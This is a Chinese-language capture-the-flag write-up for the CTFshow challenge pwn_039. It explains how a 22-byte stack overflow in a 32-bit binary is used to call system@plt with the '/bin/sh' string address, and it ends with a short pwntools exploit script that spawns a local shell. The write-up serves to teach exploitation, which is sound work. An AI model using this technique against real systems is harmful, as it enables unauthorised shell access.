---
title: "CTFshow PWN 入门 pwn_039（32位栈溢出拼接 system(\"/bin/sh\")）"
date: "2026-12-06"
category: "Pwn"
platform: "CTFshow"
tags: ["Pwn", "栈溢出", "ret2text", "32位", "ROP"]
summary: "程序将 system 与 \"/bin/sh\" 拆开存放；通过 22 字节溢出覆盖返回地址为 system@plt（0x080483A0），并按 32 位 cdecl 栈传参传入 .rodata 中的 \"/bin/sh\" 地址（0x08048750）获取 shell。"
attachments:
  - file: "files/pwn"
    title: "题目附件 pwn"
    note: "ELF 可执行文件"
  - file: "files/exp.py"
    title: "EXP 脚本"
    note: "pwntools 解题脚本"
---

## 题目信息

- **题目名称**：`pwn_039`
- **题目来源**：CTFshow — PWN — 入门（`03_栈溢出`）
- **题目提示**：`It has system and '/bin/sh', but they don't work together`
- **目标**：程序没有现成的 `system("/bin/sh")` 后门函数，但同时存在 `system@plt` 与 `"/bin/sh"` 字符串，需要通过 32 位栈帧布局手动拼接 `system("/bin/sh")` 调用。

使用 `checksec pwn` 查看程序架构与保护机制：

![checksec 检查结果](/assets/posts/ctfshow-pwn-039/checksec.jpg)

- `Arch: i386-32-little`：32 位小端序 ELF 可执行文件（函数调用使用 cdecl 栈传参）。
- `Stack: No canary found`：未开启 Canary 栈保护。
- `NX: NX enabled`：栈不可执行，需复用程序已有函数与字符串（ret2libc / 简单 ROP）。
- `PIE: No PIE (0x8048000)`：未开启地址随机化，PLT 与 `.rodata` 地址固定。
- `Stripped: No`：保留符号表。

## 解题步骤

### 1. 静态分析：溢出点 `ctfshow()` 与干扰/提示函数 `hint()`

在 IDA 中查看 `ctfshow()` 的反编译伪代码：

![ctfshow 反编译伪代码](/assets/posts/ctfshow-pwn-039/ctfshow-ida.png)

```c
ssize_t ctfshow()
{
  _BYTE buf[14]; // [esp+6h] [ebp-12h] BYREF

  return read(fd: 0, buf, nbytes: 0x32u);
}
```

结合 `[ebp-12h]`（`0x12 = 18` 字节）与 32 位 Saved EBP（`4` 字节），计算出覆盖到返回地址的偏移为 `offset = 18 + 4 = 22` 字节；`read` 最大允许读取 `0x32`（50）字节，足够放下完整 Payload。

再看程序中的 `hint()` 函数：

![hint 反编译伪代码](/assets/posts/ctfshow-pwn-039/hint-ida.png)

`hint()` 里分别调用了 `puts("/bin/sh")` 和 `system("echo 'You find me?'")`，说明程序虽然把 `system` 和 `"/bin/sh"` 拆开了，但两者都已被编译/链接进当前二进制中。

### 2. 查找 `system@plt` 与 `"/bin/sh"` 地址

1. 在 IDA Strings 窗口搜索 `/bin/sh`，跟进到 `.rodata` 段：

![Strings 窗口中的 /bin/sh](/assets/posts/ctfshow-pwn-039/strings-binsh.png)

![.rodata 段中的 /bin/sh 地址 0x08048750](/assets/posts/ctfshow-pwn-039/rodata-binsh.png)

得到字符串地址：`binsh = 0x08048750`。

2. 在 `.plt` 段找到 `_system` 的 PLT 入口地址：

![.plt 段中的 _system 地址 0x080483A0](/assets/posts/ctfshow-pwn-039/plt-system.png)

得到函数地址：`system = 0x080483A0`。

### 3. 为什么 `binsh` 用 `.rodata` 数据地址 `0x08048750`，而不是指令地址 `0x080483A0`？

这两个地址分别对应**“要执行的代码”**和**“要读取的数据参数”**，角色完全不同：

- **`0x080483A0`（`.plt` 代码段指令地址）**：存放的是 `jmp ds:off_804A014` 这条跳转指令，它是 **`system()` 函数的入口**，用来放进返回地址位置让 CPU 跳转执行；
- **`0x08048750`（`.rodata` 只读数据段地址）**：存放的是字符串字节序列 `'/bin/sh', 0`，它是 **`system(const char *command)` 的第 1 个参数（字符串指针）**。

在 32 位 x86 的 cdecl 调用约定下，参数通过栈传递。当 `ctfshow()` 执行 `ret` 跳转到 `system()` 时，期望看到的栈布局如下：

```text
[ 22 字节填充 ('a' * 22) ]  -> 覆盖 buf 与 Saved EBP
[ p32(0x080483A0)        ]  -> 覆盖 ctfshow() 的返回地址，ret 后 EIP 跳到 system@plt
[ p32(0)                 ]  -> 充当 system() 执行完后的返回地址（占位，如退出可填 exit）
[ p32(0x08048750)        ]  -> system() 的第 1 个参数：指向 .rodata 中 "/bin/sh" 的指针
```

进入 `system()` 后，函数会去读取 `[esp + 4]`（也就是 `p32(0x08048750)`）所指向的内存内容，并把它当作 Shell 命令字符串来执行。如果把指令地址 `0x080483A0` 填到参数位置，`system()` 就会把 `.plt:080483A0` 处的机器码字节当成命令字符串去解析，显然无法启动 shell；只有传入 `.rodata` 中 `"/bin/sh"` 的数据地址 `0x08048750`，才能正确执行 `system("/bin/sh")`。

### 4. EXP 与运行结果

```python
from pwn import *

p = process('./pwn')
offset = 22
binsh = 0x8048750
system = 0x080483A0
payload = b'a' * 22 + p32(system) + p32(0) + p32(binsh)
p.sendline(payload)
p.interactive()
```

本地运行 `python3 exp.py` 成功拿到 shell 并执行 `ls`：

![本地运行 exp.py 成功拿到 shell](/assets/posts/ctfshow-pwn-039/exp-run.jpg)

## 复盘

- 当没有现成的 `system("/bin/sh")` 后门函数时，只要程序本身存在 `system@plt` 和 `"/bin/sh"` 字符串（`No PIE`），就可以在 32 位下直接按 `p32(system) + p32(ret_addr) + p32(binsh)` 的栈帧结构完成调用。
- 区分**代码地址（`.text` / `.plt`，给 `EIP` 执行）**与**数据地址（`.rodata` / `.data`，作为指针参数传给函数）**，是理解栈传参与后续学习 ROP 的基础。
